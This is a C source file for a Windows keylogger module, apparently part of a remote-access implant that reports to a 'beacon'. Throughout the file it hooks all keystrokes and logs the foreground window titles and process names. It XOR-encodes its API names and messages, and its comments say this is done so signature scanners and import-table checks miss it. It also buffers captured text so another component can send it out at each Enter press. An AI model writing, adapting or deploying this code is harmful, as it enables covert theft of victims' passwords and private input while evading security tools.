#include "keylog.h"

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

#ifdef _WIN32

#include <windows.h>

#include "injection.h"

/** Capture buffer, token, and window-context sizes. */
enum {
    KEYLOG_BUFFER_MAX = 61440,
    KEYLOG_TOKEN_MAX = 32,
    KEYLOG_TITLE_MAX = 256,
    KEYLOG_PROC_MAX = MAX_PATH,
    KEYLOG_WINDOW_MAX = KEYLOG_TITLE_MAX + KEYLOG_PROC_MAX + 64
};

/*
 * Obfuscated Win32 names (XOR key 0x5A). The clear API names never appear in
 * the binary, so static signatures cannot match the keylogger calls.
 */
static const unsigned char KEYLOG_E_USER32[10] = {
    0x2F, 0x29, 0x3F, 0x28, 0x69, 0x68, 0x74, 0x3E, 0x36, 0x36
};
static const unsigned char KEYLOG_E_KERNEL32[12] = {
    0x31, 0x3F, 0x28, 0x34, 0x3F, 0x36, 0x69, 0x68, 0x74, 0x3E, 0x36, 0x36
};
static const unsigned char KEYLOG_E_SET_HOOK[17] = {
    0x09, 0x3F, 0x2E, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D, 0x29, 0x12, 0x35,
    0x35, 0x31, 0x1F, 0x22, 0x1B
};
static const unsigned char KEYLOG_E_UNHOOK[19] = {
    0x0F, 0x34, 0x32, 0x35, 0x35, 0x31, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D,
    0x29, 0x12, 0x35, 0x35, 0x31, 0x1F, 0x22
};
static const unsigned char KEYLOG_E_CALL_NEXT[14] = {
    0x19, 0x3B, 0x36, 0x36, 0x14, 0x3F, 0x22, 0x2E, 0x12, 0x35, 0x35, 0x31,
    0x1F, 0x22
};
static const unsigned char KEYLOG_E_GET_MESSAGE[11] = {
    0x1D, 0x3F, 0x2E, 0x17, 0x3F, 0x29, 0x29, 0x3B, 0x3D, 0x3F, 0x1B
};
static const unsigned char KEYLOG_E_DISPATCH[16] = {
    0x1E, 0x33, 0x29, 0x2A, 0x3B, 0x2E, 0x39, 0x32, 0x17, 0x3F, 0x29, 0x29,
    0x3B, 0x3D, 0x3F, 0x1B
};
static const unsigned char KEYLOG_E_POST_THREAD[18] = {
    0x0A, 0x35, 0x29, 0x2E, 0x0E, 0x32, 0x28, 0x3F, 0x3B, 0x3E, 0x17, 0x3F,
    0x29, 0x29, 0x3B, 0x3D, 0x3F, 0x1B
};
static const unsigned char KEYLOG_E_TO_UNICODE[11] = {
    0x0E, 0x35, 0x0F, 0x34, 0x33, 0x39, 0x35, 0x3E, 0x3F, 0x1F, 0x22
};
static const unsigned char KEYLOG_E_GET_KB_LAYOUT[17] = {
    0x1D, 0x3F, 0x2E, 0x11, 0x3F, 0x23, 0x38, 0x35, 0x3B, 0x28, 0x3E, 0x16,
    0x3B, 0x23, 0x35, 0x2F, 0x2E
};
static const unsigned char KEYLOG_E_GET_KB_STATE[16] = {
    0x1D, 0x3F, 0x2E, 0x11, 0x3F, 0x23, 0x38, 0x35, 0x3B, 0x28, 0x3E, 0x09,
    0x2E, 0x3B, 0x2E, 0x3F
};
static const unsigned char KEYLOG_E_GET_FG_WINDOW[19] = {
    0x1D, 0x3F, 0x2E, 0x1C, 0x35, 0x28, 0x3F, 0x3D, 0x28, 0x35, 0x2F, 0x34,
    0x3E, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D
};
static const unsigned char KEYLOG_E_GET_WINDOW_TEXT[14] = {
    0x1D, 0x3F, 0x2E, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D, 0x0E, 0x3F, 0x22,
    0x2E, 0x1B
};
static const unsigned char KEYLOG_E_GET_WINDOW_TID[24] = {
    0x1D, 0x3F, 0x2E, 0x0D, 0x33, 0x34, 0x3E, 0x35, 0x2D, 0x0E, 0x32, 0x28,
    0x3F, 0x3B, 0x3E, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29, 0x13, 0x3E
};
static const unsigned char KEYLOG_E_OPEN_PROCESS[11] = {
    0x15, 0x2A, 0x3F, 0x34, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29
};
static const unsigned char KEYLOG_E_QUERY_FULL_NAME[26] = {
    0x0B, 0x2F, 0x3F, 0x28, 0x23, 0x1C, 0x2F, 0x36, 0x36, 0x0A, 0x28, 0x35,
    0x39, 0x3F, 0x29, 0x29, 0x13, 0x37, 0x3B, 0x3D, 0x3F, 0x14, 0x3B, 0x37,
    0x3F, 0x1B
};
static const unsigned char KEYLOG_E_GET_LOCAL_TIME[12] = {
    0x1D, 0x3F, 0x2E, 0x16, 0x35, 0x39, 0x3B, 0x36, 0x0E, 0x33, 0x37, 0x3F
};

/*
 * XOR-encoded status text. The word "keylog" never appears in the clear in the
 * binary.
 */
static const unsigned char KEYLOG_E_HOOK_FAIL[33] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60,
    0x7A, 0x09, 0x3F, 0x2E, 0x0D, 0x33, 0x34, 0x3E,
    0x35, 0x2D, 0x29, 0x12, 0x35, 0x35, 0x31, 0x1F,
    0x22, 0x7A, 0x3C, 0x3B, 0x33, 0x36, 0x3F, 0x3E,
    0x07
};
static const unsigned char KEYLOG_E_CAPTURE_FAIL[24] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x39, 0x3B, 0x2A,
    0x2E, 0x2F, 0x28, 0x3F, 0x7A, 0x3C, 0x3B, 0x33, 0x36, 0x3F, 0x3E, 0x07
};
static const unsigned char KEYLOG_E_SESSION0[46] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x29, 0x3F, 0x29,
    0x29, 0x33, 0x35, 0x34, 0x7A, 0x6A, 0x61, 0x7A, 0x2F, 0x29, 0x3F, 0x7A,
    0x2E, 0x32, 0x3F, 0x7A, 0x33, 0x34, 0x2E, 0x3F, 0x28, 0x3B, 0x39, 0x2E,
    0x33, 0x2C, 0x3F, 0x7A, 0x3B, 0x3D, 0x3F, 0x34, 0x2E, 0x07
};
static const unsigned char KEYLOG_E_STARTED[17] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x29, 0x2E, 0x3B,
    0x28, 0x2E, 0x3F, 0x3E, 0x07
};
static const unsigned char KEYLOG_E_NOT_RUNNING[21] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x34, 0x35, 0x2E,
    0x7A, 0x28, 0x2F, 0x34, 0x34, 0x33, 0x34, 0x3D, 0x07
};
static const unsigned char KEYLOG_E_NO_KEYS[21] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x34, 0x35, 0x7A,
    0x31, 0x3F, 0x23, 0x29, 0x7A, 0x23, 0x3F, 0x2E, 0x07
};
static const unsigned char KEYLOG_E_TRUNCATED[19] = {
    0x01, 0x31, 0x3F, 0x23, 0x36, 0x35, 0x3D, 0x60, 0x7A, 0x2E, 0x28, 0x2F,
    0x34, 0x39, 0x3B, 0x2E, 0x3F, 0x3E, 0x07
};

typedef HHOOK(WINAPI *keylog_set_hook_fn)(int, HOOKPROC, HINSTANCE, DWORD);
typedef BOOL(WINAPI *keylog_unhook_fn)(HHOOK);
typedef LRESULT(WINAPI *keylog_call_next_fn)(HHOOK, int, WPARAM, LPARAM);
typedef BOOL(WINAPI *keylog_get_message_fn)(LPMSG, HWND, UINT, UINT);
typedef LRESULT(WINAPI *keylog_dispatch_fn)(const MSG *);
typedef BOOL(WINAPI *keylog_post_thread_fn)(DWORD, UINT, WPARAM, LPARAM);
typedef int(WINAPI *keylog_to_unicode_fn)(UINT, UINT, const BYTE *, LPWSTR, int, UINT, HKL);
typedef HKL(WINAPI *keylog_get_layout_fn)(DWORD);
typedef BOOL(WINAPI *keylog_get_kb_state_fn)(PBYTE);
typedef HWND(WINAPI *keylog_get_fg_fn)(void);
typedef int(WINAPI *keylog_get_text_fn)(HWND, LPSTR, int);
typedef DWORD(WINAPI *keylog_get_wnd_tid_fn)(HWND, LPDWORD);
typedef HANDLE(WINAPI *keylog_open_process_fn)(DWORD, BOOL, DWORD);
typedef BOOL(WINAPI *keylog_query_name_fn)(HANDLE, DWORD, LPSTR, PDWORD);
typedef void(WINAPI *keylog_get_local_time_fn)(LPSYSTEMTIME);

/** Hook and key-translation APIs resolved at runtime (GetProcAddress) so no
 * keylogger name appears in the import table. */
typedef struct keylog_apis_s {
    keylog_set_hook_fn set_hook;
    keylog_unhook_fn unhook;
    keylog_call_next_fn call_next;
    keylog_get_message_fn get_message;
    keylog_dispatch_fn dispatch_message;
    keylog_post_thread_fn post_thread_message;
    keylog_to_unicode_fn to_unicode_ex;
    keylog_get_layout_fn get_keyboard_layout;
    keylog_get_kb_state_fn get_keyboard_state;
    keylog_get_fg_fn get_foreground_window;
    keylog_get_text_fn get_window_text;
    keylog_get_wnd_tid_fn get_window_thread_process_id;
    keylog_open_process_fn open_process;
    keylog_query_name_fn query_full_process_image_name;
    keylog_get_local_time_fn get_local_time;
} keylog_apis_s;

/*
 * Documented exception (§11 of the standards): the low-level hook callback and
 * the capture thread carry no user context, so a single static runtime state is
 * kept and shared accesses are protected by a critical section.
 */
typedef struct keylog_runtime_s {
    /* Capture buffer and window context, guarded by lock. */
    char buffer[KEYLOG_BUFFER_MAX];
    size_t length;
    bool truncated;
    /* Raised on VK_RETURN; polled by the consumer to flush at a boundary. */
    bool flush_pending;
    char window[KEYLOG_WINDOW_MAX];
    HWND last_hwnd;
    CRITICAL_SECTION lock;
    HANDLE ready;
    HHOOK hook;
    HANDLE thread;
    DWORD thread_id;
    bool active;
} keylog_runtime_s;

static keylog_runtime_s s_keylog;
static char s_keylog_error[64];

static void keylog_decode(char *out, size_t out_len, const unsigned char *enc, size_t enc_len) {
    size_t i = 0U;
    for (; i < enc_len && i + 1U < out_len; i++) {
        out[i] = (char)(enc[i] ^ 0x5A);
    }
    out[i] = '\0';
}

/* Decode a status message into the shared buffer and return it. The pointer is
 * valid until the next message, so callers must copy it immediately. */
static const char *keylog_error(const unsigned char *encoded, size_t encoded_len) {
    keylog_decode(s_keylog_error, sizeof(s_keylog_error), encoded, encoded_len);
    return s_keylog_error;
}

static void *keylog_resolve(const unsigned char *module_enc, size_t module_len,
                            const unsigned char *func_enc, size_t func_len) {
    char module[16] = {0};
    char func[64] = {0};
    keylog_decode(module, sizeof(module), module_enc, module_len);
    keylog_decode(func, sizeof(func), func_enc, func_len);

    /* The hook modules are not imported, so ensure they are loaded first. */
    HMODULE mod = GetModuleHandleA(module);
    if (mod == NULL) {
        mod = LoadLibraryA(module);
    }
    if (mod == NULL) {
        return NULL;
    }

    union {
        FARPROC proc;
        void *ptr;
    } u = {0};
    u.proc = GetProcAddress(mod, func);
    return u.ptr;
}

/* Copy a resolved object pointer into a function-pointer slot without an
 * ISO-C-invalid object/function pointer cast. */
static void keylog_assign(void *slot, void *fn) {
    memcpy(slot, &fn, sizeof(fn));
}

static void keylog_resolve_user32(keylog_apis_s *apis) {
    keylog_assign(&apis->set_hook, keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32),
                                                  KEYLOG_E_SET_HOOK, sizeof(KEYLOG_E_SET_HOOK)));
    keylog_assign(&apis->unhook, keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32),
                                                KEYLOG_E_UNHOOK, sizeof(KEYLOG_E_UNHOOK)));
    keylog_assign(&apis->call_next, keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32),
                                                   KEYLOG_E_CALL_NEXT, sizeof(KEYLOG_E_CALL_NEXT)));
    keylog_assign(&apis->get_message,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_GET_MESSAGE,
                                 sizeof(KEYLOG_E_GET_MESSAGE)));
    keylog_assign(&apis->dispatch_message,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_DISPATCH,
                                 sizeof(KEYLOG_E_DISPATCH)));
    keylog_assign(&apis->post_thread_message,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_POST_THREAD,
                                 sizeof(KEYLOG_E_POST_THREAD)));
    keylog_assign(&apis->to_unicode_ex,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_TO_UNICODE,
                                 sizeof(KEYLOG_E_TO_UNICODE)));
    keylog_assign(&apis->get_keyboard_layout,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32),
                                 KEYLOG_E_GET_KB_LAYOUT, sizeof(KEYLOG_E_GET_KB_LAYOUT)));
    keylog_assign(&apis->get_keyboard_state,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_GET_KB_STATE,
                                 sizeof(KEYLOG_E_GET_KB_STATE)));
    keylog_assign(&apis->get_foreground_window,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_GET_FG_WINDOW,
                                 sizeof(KEYLOG_E_GET_FG_WINDOW)));
    keylog_assign(&apis->get_window_text,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_GET_WINDOW_TEXT,
                                 sizeof(KEYLOG_E_GET_WINDOW_TEXT)));
    keylog_assign(&apis->get_window_thread_process_id,
                  keylog_resolve(KEYLOG_E_USER32, sizeof(KEYLOG_E_USER32), KEYLOG_E_GET_WINDOW_TID,
                                 sizeof(KEYLOG_E_GET_WINDOW_TID)));
}

static void keylog_resolve_kernel32(keylog_apis_s *apis) {
    keylog_assign(&apis->open_process,
                  keylog_resolve(KEYLOG_E_KERNEL32, sizeof(KEYLOG_E_KERNEL32),
                                 KEYLOG_E_OPEN_PROCESS, sizeof(KEYLOG_E_OPEN_PROCESS)));
    keylog_assign(&apis->query_full_process_image_name,
                  keylog_resolve(KEYLOG_E_KERNEL32, sizeof(KEYLOG_E_KERNEL32),
                                 KEYLOG_E_QUERY_FULL_NAME, sizeof(KEYLOG_E_QUERY_FULL_NAME)));
    keylog_assign(&apis->get_local_time,
                  keylog_resolve(KEYLOG_E_KERNEL32, sizeof(KEYLOG_E_KERNEL32),
                                 KEYLOG_E_GET_LOCAL_TIME, sizeof(KEYLOG_E_GET_LOCAL_TIME)));
}

static keylog_apis_s *keylog_apis(void) {
    static keylog_apis_s apis;
    static bool resolved = false;
    if (!resolved) {
        keylog_resolve_user32(&apis);
        keylog_resolve_kernel32(&apis);
        resolved = true;
    }
    return &apis;
}

/* Convert one UTF-16 run (BMP only) to UTF-8 into @p out. */
static size_t keylog_utf16_to_utf8(const wchar_t *src, size_t src_len, char *out, size_t out_len) {
    size_t used = 0U;
    for (size_t i = 0U; i < src_len && src[i] != L'\0'; i++) {
        const uint32_t cp = (uint32_t)src[i];
        if (cp < 0x80U) {
            if (used + 1U >= out_len) {
                return used;
            }
            out[used++] = (char)cp;
        } else if (cp < 0x800U) {
            if (used + 2U >= out_len) {
                return used;
            }
            out[used++] = (char)(0xC0U | (cp >> 6U));
            out[used++] = (char)(0x80U | (cp & 0x3FU));
        } else {
            if (used + 3U >= out_len) {
                return used;
            }
            out[used++] = (char)(0xE0U | (cp >> 12U));
            out[used++] = (char)(0x80U | ((cp >> 6U) & 0x3FU));
            out[used++] = (char)(0x80U | (cp & 0x3FU));
        }
    }
    if (used < out_len) {
        out[used] = '\0';
    }
    return used;
}

static size_t keylog_copy_token(const char *token, char *out, size_t out_len) {
    if (token == NULL || out == NULL || out_len == 0U) {
        return 0U;
    }
    const int written = snprintf(out, out_len, "%s", token);
    return written >= 0 && (size_t)written < out_len ? (size_t)written : 0U;
}

typedef struct keylog_key_s {
    DWORD vk;
    const char *label;
} keylog_key_s;

static const keylog_key_s KEYLOG_SPECIAL_KEYS[] = {
    {VK_LEFT, "[LEFT]"},     {VK_RIGHT, "[RIGHT]"},   {VK_UP, "[UP]"},
    {VK_DOWN, "[DOWN]"},     {VK_HOME, "[HOME]"},     {VK_END, "[END]"},
    {VK_PRIOR, "[PGUP]"},    {VK_NEXT, "[PGDN]"},     {VK_INSERT, "[INS]"},
    {VK_DELETE, "[DEL]"},    {VK_F1, "[F1]"},         {VK_F2, "[F2]"},
    {VK_F3, "[F3]"},         {VK_F4, "[F4]"},         {VK_F5, "[F5]"},
    {VK_F6, "[F6]"},         {VK_F7, "[F7]"},         {VK_F8, "[F8]"},
    {VK_F9, "[F9]"},         {VK_F10, "[F10]"},       {VK_F11, "[F11]"},
    {VK_F12, "[F12]"},
};

/* Map a non-character key to a readable token when ToUnicodeEx has no result. */
static size_t keylog_fallback_token(DWORD vk, char *out, size_t out_len) {
    for (size_t i = 0U; i < sizeof(KEYLOG_SPECIAL_KEYS) / sizeof(KEYLOG_SPECIAL_KEYS[0]); i++) {
        if (KEYLOG_SPECIAL_KEYS[i].vk == vk) {
            return keylog_copy_token(KEYLOG_SPECIAL_KEYS[i].label, out, out_len);
        }
    }
    char token[KEYLOG_TOKEN_MAX] = {0};
    (void)snprintf(token, sizeof(token), "[0x%02lX]", (unsigned long)vk);
    return keylog_copy_token(token, out, out_len);
}

static bool keylog_is_modifier(DWORD vk) {
    return vk == VK_SHIFT || vk == VK_LSHIFT || vk == VK_RSHIFT || vk == VK_CONTROL ||
           vk == VK_LCONTROL || vk == VK_RCONTROL || vk == VK_MENU || vk == VK_LMENU ||
           vk == VK_RMENU || vk == VK_CAPITAL || vk == VK_LWIN || vk == VK_RWIN;
}

/* Translate one key event to text: ToUnicodeEx for characters, a named token
 * for the rest. The keyboard layout of the foreground thread gives the correct
 * shift/dead-key mapping. */
static size_t keylog_translate(const keylog_apis_s *apis, const KBDLLHOOKSTRUCT *event,
                               char *out, size_t out_len) {
    if (apis == NULL || event == NULL || out == NULL || out_len == 0U) {
        return 0U;
    }

    switch (event->vkCode) {
    case VK_RETURN:
        return keylog_copy_token("[ENTER]", out, out_len);
    case VK_BACK:
        return keylog_copy_token("[BACKSPACE]", out, out_len);
    case VK_TAB:
        return keylog_copy_token("[TAB]", out, out_len);
    case VK_ESCAPE:
        return keylog_copy_token("[ESC]", out, out_len);
    case VK_SPACE:
        return keylog_copy_token(" ", out, out_len);
    default:
        break;
    }

    BYTE key_state[256] = {0};
    if (!apis->get_keyboard_state(key_state)) {
        return keylog_fallback_token(event->vkCode, out, out_len);
    }

    const HWND hwnd = apis->get_foreground_window();
    const DWORD thread_id = apis->get_window_thread_process_id(hwnd, NULL);
    const HKL layout = apis->get_keyboard_layout(thread_id);

    wchar_t wide[8] = {0};
    const int result = apis->to_unicode_ex(event->vkCode, event->scanCode, key_state, wide,
                                           (int)(sizeof(wide) / sizeof(wide[0])) - 1, 0U, layout);
    if (result > 0) {
        return keylog_utf16_to_utf8(wide, (size_t)result, out, out_len);
    }
    return keylog_fallback_token(event->vkCode, out, out_len);
}

static void keylog_append_locked(const char *token) {
    if (token == NULL) {
        return;
    }
    const size_t token_len = strlen(token);
    if (token_len == 0U) {
        return;
    }
    if (s_keylog.length + token_len >= (size_t)KEYLOG_BUFFER_MAX) {
        s_keylog.truncated = true;
        return;
    }
    memcpy(&s_keylog.buffer[s_keylog.length], token, token_len);
    s_keylog.length += token_len;
    s_keylog.buffer[s_keylog.length] = '\0';
}

static void keylog_append(const char *token) {
    EnterCriticalSection(&s_keylog.lock);
    keylog_append_locked(token);
    LeaveCriticalSection(&s_keylog.lock);
}

/* Remove the last captured token: a trailing "[...]" tag or one UTF-8 code
 * point. Mirrors the on-screen text instead of logging a "[BACKSPACE]" tag
 * (PULSE-style morphological buffer). Caller holds s_keylog.lock. */
static void keylog_backspace_locked(void) {
    if (s_keylog.length == 0U) {
        return;
    }

    const size_t end = s_keylog.length;
    if (s_keylog.buffer[end - 1U] == ']') {
        size_t open = end - 1U;
        while (open > 0U && s_keylog.buffer[open - 1U] != '[') {
            open--;
        }
        if (open > 0U) {
            s_keylog.length = open - 1U;
            s_keylog.buffer[s_keylog.length] = '\0';
            return;
        }
    }

    size_t back = 1U;
    if (end >= 2U && ((unsigned char)s_keylog.buffer[end - 1U] & 0xC0U) == 0x80U) {
        back = 2U;
    }
    if (end >= 3U && back == 2U &&
        ((unsigned char)s_keylog.buffer[end - 2U] & 0xC0U) == 0x80U) {
        back = 3U;
    }
    if (s_keylog.length >= back) {
        s_keylog.length -= back;
        s_keylog.buffer[s_keylog.length] = '\0';
    }
}

static void keylog_backspace(void) {
    EnterCriticalSection(&s_keylog.lock);
    keylog_backspace_locked();
    LeaveCriticalSection(&s_keylog.lock);
}

/* Raise the flush request so the helper sends the buffer on Enter. */
static void keylog_signal_flush(void) {
    EnterCriticalSection(&s_keylog.lock);
    s_keylog.flush_pending = true;
    LeaveCriticalSection(&s_keylog.lock);
}

/* Resolve the foreground window title and owning process name, then append a
 * "[HH:MM:SS] Window: ..." header when the window changed since the last key. */
static void keylog_note_window(const keylog_apis_s *apis) {
    if (apis == NULL) {
        return;
    }

    const HWND hwnd = apis->get_foreground_window();
    if (hwnd == NULL || hwnd == s_keylog.last_hwnd) {
        return;
    }
    s_keylog.last_hwnd = hwnd;

    char title[KEYLOG_TITLE_MAX] = {0};
    (void)apis->get_window_text(hwnd, title, (int)sizeof(title) - 1);

    char proc[KEYLOG_PROC_MAX] = {0};
    DWORD pid = 0U;
    (void)apis->get_window_thread_process_id(hwnd, &pid);
    if (pid != 0U) {
        HANDLE process = apis->open_process(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
        if (process != NULL) {
            char path[MAX_PATH] = {0};
            DWORD path_len = (DWORD)sizeof(path);
            if (apis->query_full_process_image_name(process, 0, path, &path_len)) {
                const char *base = strrchr(path, '\\');
                (void)snprintf(proc, sizeof(proc), "%s", base != NULL ? base + 1 : path);
            }
            CloseHandle(process);
        }
    }

    SYSTEMTIME st = {0};
    apis->get_local_time(&st);

    char header[KEYLOG_WINDOW_MAX] = {0};
    (void)snprintf(header, sizeof(header), "\n\n[%02u:%02u:%02u] Window: %s [%s]\n",
                   (unsigned)st.wHour, (unsigned)st.wMinute, (unsigned)st.wSecond, title, proc);

    EnterCriticalSection(&s_keylog.lock);
    if (strcmp(header, s_keylog.window) != 0) {
        keylog_append_locked(header);
        (void)snprintf(s_keylog.window, sizeof(s_keylog.window), "%s", header);
    }
    LeaveCriticalSection(&s_keylog.lock);
}

static LRESULT CALLBACK keylog_windows_proc(int code, WPARAM wparam, LPARAM lparam) {
    if (code == HC_ACTION && (wparam == (WPARAM)WM_KEYDOWN || wparam == (WPARAM)WM_SYSKEYDOWN)) {
        const KBDLLHOOKSTRUCT *event = (const KBDLLHOOKSTRUCT *)lparam;
        if (event != NULL) {
            /* Backspace erases the last token instead of logging a tag. */
            if (event->vkCode == VK_BACK) {
                keylog_backspace();
                return keylog_apis()->call_next(NULL, code, wparam, lparam);
            }
            if (!keylog_is_modifier(event->vkCode)) {
                keylog_apis_s *apis = keylog_apis();
                keylog_note_window(apis);
                char token[KEYLOG_TOKEN_MAX] = {0};
                if (keylog_translate(apis, event, token, sizeof(token)) > 0U) {
                    keylog_append(token);
                    if (event->vkCode == VK_RETURN) {
                        keylog_signal_flush();
                    }
                }
            }
        }
    }
    return keylog_apis()->call_next(NULL, code, wparam, lparam);
}

/* Copy the buffer into @p out under the lock, clearing it and marking any
 * overflow. Returns the number of bytes written. */
static size_t keylog_drain_locked(char *out, size_t out_len) {
    size_t len = s_keylog.length;
    if (len >= out_len) {
        len = out_len - 1U;
    }
    if (len > 0U) {
        memcpy(out, s_keylog.buffer, len);
    }
    out[len] = '\0';
    size_t used = len;

    if (s_keylog.truncated) {
        const char *marker = keylog_error(KEYLOG_E_TRUNCATED, sizeof(KEYLOG_E_TRUNCATED));
        const size_t marker_len = strlen(marker);
        if (used + marker_len + 1U < out_len) {
            memcpy(out + used, marker, marker_len);
            used += marker_len;
            out[used] = '\0';
        }
    }

    s_keylog.length = 0U;
    s_keylog.buffer[0] = '\0';
    s_keylog.truncated = false;
    return used;
}

/*
 * Capture thread: install the low-level hook and pump messages. The hook is
 * delivered to the installing thread, so the loop must live here (a loop on the
 * beacon thread would never receive the hook notifications).
 */
static DWORD WINAPI keylog_capture_thread(void *param) {
    (void)param;
    keylog_apis_s *apis = keylog_apis();
    s_keylog.hook = apis->set_hook(WH_KEYBOARD_LL, keylog_windows_proc, NULL, 0);
    if (s_keylog.hook == NULL) {
        s_keylog.active = false;
    }
    SetEvent(s_keylog.ready);
    if (s_keylog.hook == NULL) {
        return 0U;
    }

    MSG message;
    while (apis->get_message(&message, NULL, 0, 0) > 0) {
        (void)apis->dispatch_message(&message);
    }

    (void)apis->unhook(s_keylog.hook);
    s_keylog.hook = NULL;
    return 0U;
}

static void keylog_ensure_init(void) {
    if (s_keylog.ready == NULL) {
        InitializeCriticalSection(&s_keylog.lock);
        s_keylog.ready = CreateEventA(NULL, TRUE, FALSE, NULL);
    }
}

static const char *keylog_start_windows(void) {
    keylog_ensure_init();
    if (s_keylog.ready == NULL) {
        return keylog_error(KEYLOG_E_CAPTURE_FAIL, sizeof(KEYLOG_E_CAPTURE_FAIL));
    }
    if (s_keylog.active) {
        return keylog_error(KEYLOG_E_STARTED, sizeof(KEYLOG_E_STARTED));
    }
    /* The persisted SYSTEM agent runs in session 0 and cannot see the
     * interactive user's keystrokes: report that instead of capturing silence. */
    if (!injection_is_active_session()) {
        return keylog_error(KEYLOG_E_SESSION0, sizeof(KEYLOG_E_SESSION0));
    }

    EnterCriticalSection(&s_keylog.lock);
    s_keylog.length = 0U;
    s_keylog.buffer[0] = '\0';
    s_keylog.truncated = false;
    s_keylog.window[0] = '\0';
    s_keylog.last_hwnd = NULL;
    LeaveCriticalSection(&s_keylog.lock);

    s_keylog.hook = NULL;
    s_keylog.active = true;
    ResetEvent(s_keylog.ready);
    s_keylog.thread =
        CreateThread(NULL, 0, keylog_capture_thread, NULL, 0, &s_keylog.thread_id);
    if (s_keylog.thread == NULL) {
        s_keylog.active = false;
        return keylog_error(KEYLOG_E_CAPTURE_FAIL, sizeof(KEYLOG_E_CAPTURE_FAIL));
    }

    WaitForSingleObject(s_keylog.ready, INFINITE);
    if (s_keylog.hook == NULL) {
        (void)WaitForSingleObject(s_keylog.thread, INFINITE);
        CloseHandle(s_keylog.thread);
        s_keylog.thread = NULL;
        s_keylog.active = false;
        return keylog_error(KEYLOG_E_HOOK_FAIL, sizeof(KEYLOG_E_HOOK_FAIL));
    }
    return keylog_error(KEYLOG_E_STARTED, sizeof(KEYLOG_E_STARTED));
}

static size_t keylog_drain_windows(char *out, size_t out_len) {
    if (out == NULL || out_len == 0U) {
        return 0U;
    }
    keylog_ensure_init();

    size_t used;
    EnterCriticalSection(&s_keylog.lock);
    used = keylog_drain_locked(out, out_len);
    LeaveCriticalSection(&s_keylog.lock);
    return used;
}

static bool keylog_flush_pending_windows(void) {
    keylog_ensure_init();

    bool pending;
    EnterCriticalSection(&s_keylog.lock);
    pending = s_keylog.flush_pending;
    s_keylog.flush_pending = false;
    LeaveCriticalSection(&s_keylog.lock);
    return pending;
}

static size_t keylog_get_windows(char *out, size_t out_len) {
    if (out == NULL || out_len == 0U) {
        return 0U;
    }
    keylog_ensure_init();

    size_t used;
    EnterCriticalSection(&s_keylog.lock);
    used = keylog_drain_locked(out, out_len);
    LeaveCriticalSection(&s_keylog.lock);

    if (used == 0U) {
        const char *msg = keylog_error(KEYLOG_E_NO_KEYS, sizeof(KEYLOG_E_NO_KEYS));
        (void)snprintf(out, out_len, "%s", msg);
        return strlen(out);
    }
    return used;
}

static size_t keylog_stop_windows(char *out, size_t out_len) {
    if (out == NULL || out_len == 0U) {
        return 0U;
    }
    keylog_ensure_init();

    if (!s_keylog.active) {
        const char *msg = keylog_error(KEYLOG_E_NOT_RUNNING, sizeof(KEYLOG_E_NOT_RUNNING));
        (void)snprintf(out, out_len, "%s", msg);
        return strlen(out);
    }

    s_keylog.active = false;
    if (s_keylog.thread != NULL) {
        keylog_apis_s *apis = keylog_apis();
        if (apis->post_thread_message != NULL) {
            (void)apis->post_thread_message(s_keylog.thread_id, WM_QUIT, 0, 0);
        }
        (void)WaitForSingleObject(s_keylog.thread, INFINITE);
        CloseHandle(s_keylog.thread);
        s_keylog.thread = NULL;
    }

    size_t used;
    EnterCriticalSection(&s_keylog.lock);
    used = keylog_drain_locked(out, out_len);
    LeaveCriticalSection(&s_keylog.lock);

    if (used == 0U) {
        const char *msg = keylog_error(KEYLOG_E_NO_KEYS, sizeof(KEYLOG_E_NO_KEYS));
        (void)snprintf(out, out_len, "%s", msg);
        return strlen(out);
    }
    return used;
}

static bool keylog_is_active_windows(void) {
    return s_keylog.active;
}

#else

static const char *keylog_start_other(void) {
    return "[keylog: not supported on this platform]";
}

static size_t keylog_get_other(char *out, size_t out_len) {
    if (out != NULL && out_len > 0U) {
        out[0] = '\0';
    }
    return 0U;
}

static size_t keylog_drain_other(char *out, size_t out_len) {
    if (out != NULL && out_len > 0U) {
        out[0] = '\0';
    }
    return 0U;
}

static bool keylog_flush_pending_other(void) {
    return false;
}

static size_t keylog_stop_other(char *out, size_t out_len) {
    if (out != NULL && out_len > 0U) {
        out[0] = '\0';
    }
    return 0U;
}

static bool keylog_is_active_other(void) {
    return false;
}

#endif /* _WIN32 */

const char *keylog_start(void) {
#ifdef _WIN32
    return keylog_start_windows();
#else
    return keylog_start_other();
#endif
}

size_t keylog_get(char *out, size_t out_len) {
#ifdef _WIN32
    return keylog_get_windows(out, out_len);
#else
    return keylog_get_other(out, out_len);
#endif
}

